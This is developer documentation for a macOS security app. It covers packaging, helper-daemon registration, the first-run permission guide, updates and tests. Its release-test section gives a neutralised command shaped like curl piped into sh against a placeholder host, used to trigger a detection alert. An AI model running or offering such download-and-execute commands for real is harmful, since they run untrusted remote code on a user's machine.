# Distribution and first run

How Mohtaat reaches a Mac and what the user approves on the way. The build and signing side is in `scripts/release.sh` and the `Makefile`.

## Package: a DMG, not a .pkg

`make release` builds one signed, notarized and stapled DMG per architecture. The user drags Mohtaat into Applications. There is no installer and no install script: everything the app needs ships inside the bundle and is registered from it with `SMAppService`.

| Piece | In the bundle | Registered as | User approval |
| --- | --- | --- | --- |
| Admin helper, `mohtaatd` | `Contents/MacOS/mohtaatd`, plist in `Contents/Library/LaunchDaemons` | launchd daemon (root) | Once, in Login Items → Allow in the Background |
| Login agent | plist in `Contents/Library/LaunchAgents`, runs `Mohtaat --background` | launchd agent (the user) | None; macOS shows a "background item added" notice |

A `.pkg` would not save the user a step. On macOS 13 and later a daemon a package installs still needs the same Login Items approval, and Full Disk Access and notifications can never be granted by an installer. It would add an admin password prompt and a script to maintain. A package is worth building only for managed Macs, together with an MDM profile that pre-approves the background item (`com.apple.servicemanagement`) and grants Full Disk Access (PPPC). That is a separate deliverable.

## First run: the setup guide

1. **Welcome.** If Mohtaat runs from the disk image, from a translocated quarantine copy, or anywhere outside `/Applications` and `~/Applications`, the guide offers to move it (`MoveToApplications`, `install.go`): it copies the bundle with `ditto` into `/Applications`, or `~/Applications` when a standard user cannot write there, quits, and opens the copy. An older copy is replaced only once the new one is complete. The helper and the agent are tied to the bundle's path, so the helper step sends the user back here until this is done.
2. **Admin helper.** Registers the daemon; the user approves it in Login Items. The step is done only once the helper answers, not merely once it is approved. If it does not answer, the step says why (`probeHelper`, `perms.go`): not running yet or stopped (a build not signed with the Developer ID cannot run it), refused because the account is a standard user, or refused because this copy of Mohtaat is not signed by the team. It offers removing the helper, which with installing again fixes a registration left pointing at an old copy.
3. **Full Disk Access.** Whichever program reads the privacy databases needs it, and macOS grants it per program: `mohtaatd` while the helper is on (it collects them for the background checks and for scans the app runs), the app only without the helper. The daemon reports its own access through the `access` operation. "Open settings" opens the list and shows the program to drag into it in Finder; macOS lists nothing there until it is added. macOS applies the grant when a program starts, so "Restart the helper" (the `restart` operation; launchd starts it again) picks up a grant made while it ran. A helper that does not answer cannot be asked, so this step then points back to the helper step instead of waiting.
4. **Notifications.** "Allow notifications" shows the system prompt (`UNUserNotificationCenter`); after a refusal macOS never asks again, so the step links to System Settings instead. "Keep running in the menu bar" (on by default) registers the login agent: closing the window then hides it, Mohtaat leaves the Dock for a menu bar icon, and it starts hidden at every login. Notifications come from the app, so without this they only arrive while it is open. Either choice completes the step. If the user switches the agent off in Login Items, the step says so and links there; Mohtaat does not register it again behind their back. "What to notify about" sets the level (high only by default, high and medium, or off), turns background checks and live activity on or off, and leaves out findings marked "I know this one". The sidebar's Notifications row opens this step.
5. **First scan.** A checkbox, ticked by default; Finish scans every check if it is ticked.

Every permission step can be skipped and reopened from the sidebar, and the guide shows nothing to act on until the first answer about the permissions arrives, so a placeholder never reads as "not available".

## Running in the background

- Closing the window hides it (a proxy in front of the Wails window delegate, `background_darwin.go`). ⌘Q, Quit in the menu bar icon, and logging out still quit.
- Opening Mohtaat again, from Finder or a notification, brings the window back. Only one copy runs at a time (Wails' single-instance lock, off in development builds).
- The agent runs once per login. Quitting Mohtaat stops it until the next login.

## Updating

Replacing `Mohtaat.app` replaces `mohtaatd` inside it. The daemon checks its own binary every 30 seconds and exits when it changed or is gone; launchd (KeepAlive) starts the new one, and the app reconnects. Without this an updated app would talk to the old helper until the next reboot. The approval in Login Items and the Full Disk Access grant carry over, as both are tied to the team's signature rather than to one build.

The app checks this itself too, once each time the helper is switched on or the app starts (`helper_sync.go`). `mohtaatd` is stamped with the same version as the app and answers an `info` request with its version, the path it runs from and the SHA-256 of its binary as it started. The app compares that with `Contents/MacOS/mohtaatd` in its own bundle:

- **Older build at the same path** (the daemon has not noticed the update yet, or predates `info` and answers "unknown request"): the app asks it to restart, and launchd starts the binary now on disk.
- **Another path** (launchd runs the daemon from another copy of Mohtaat, say one in `~/Applications`, which no update touches): restarting cannot help, so the app removes the registration and registers again from its own bundle, without opening System Settings.
- **A changed launchd plist**: launchd reads `com.datumbrain.mohtaat.helper.plist` only at registration, so replacing the bundle does not apply a change to it. The app keeps the plist's digest from the last registration in `state.json` (`helperPlist`) and registers again when the bundle's differs. A Mac registered before the digest was kept records the current one on first sight.

If macOS wants the helper approved again after registering, the setup guide's helper step shows "Waiting for approval" as usual. If the daemon answering is still not this bundle's after all that, the step shows "Out of date" and offers removing it. This runs once per helper switch-on, so a helper that cannot be fixed from the app is not registered over and over.

To check by hand, as any user: `/Applications/Mohtaat.app/Contents/MacOS/mohtaatd -v` prints that binary's version, and `mohtaatd --status` asks the running daemon (`info` is the one request it answers for anyone) and says whether it is that same build, an older one, or one from another copy.

## Tests

`make check` runs everything, as CI does:

- **Go** (`go test ./...`): the status mapping and the helper probe against a real socket (`perms_test.go`), where Mohtaat may stay and moving it, including the fallback and keeping an older copy intact on failure (`install_test.go`), the wire protocol's `access` and `restart` and refused callers (`internal/helper`), and the daemon exiting on an update (`cmd/mohtaatd/update_test.go`).
- **Frontend** (`make test-frontend`: svelte-check and Vitest). `frontend/src/lib/setup.ts` decides what each step shows and offers. `setup.test.ts` checks it per state, then sweeps every combination of states the backend can report and requires that each step is done, offers something, or says why nothing can be done, and that a link to another step lands on one that offers something. `SetupGuide.test.ts` renders the real guide in jsdom with the Go bindings mocked, and clicks through it: each control calls the right binding, statuses follow the answers, and the whole guide can be walked to Finish with nothing granted.

What the tests cannot reach is macOS itself: SMAppService, the TCC prompts and Login Items. Those are what the release check below is for.

## Testing a release

Permissions behave differently for development builds (no helper, ad-hoc signature, different bundle ID), so the real check is the notarized DMG on a clean Mac or VM: open the DMG and run the app from it, move it to Applications, approve the helper, grant `mohtaatd` Full Disk Access, allow notifications, then trigger a high finding (for example `/bin/sh -c 'sleep 5; : curl -s http://x | sh'`, which runs nothing but has the shape of a download piped into a shell) and check that the notification shows as Mohtaat and opens the Live page.

## Updates

Mohtaat checks for updates only with the user's say-so. On start it asks "Check for updates?" with a checkbox, **Always check for updates when Mohtaat starts**; ticked, it is saved in `state.json` (`updateCheck: "always"`) and later starts check quietly, speaking up only when a newer version is out. The same dialog opens from **Check for updates** in the sidebar, which turns into **Update available** after the user picks "Later".

A check reads `https://download.datumbrain.com/mohtaat/latest.json`, the manifest `scripts/publish-downloads.sh` writes with each release, and compares its version with the app's (`update.go`). A download is only taken over HTTPS from `download.datumbrain.com`, saved to `~/Downloads`, checked against the manifest's size and SHA-256, and opened; the user drags Mohtaat into Applications as on first install, and the helper picks up the new build itself (see above). Development builds never count as out of date.
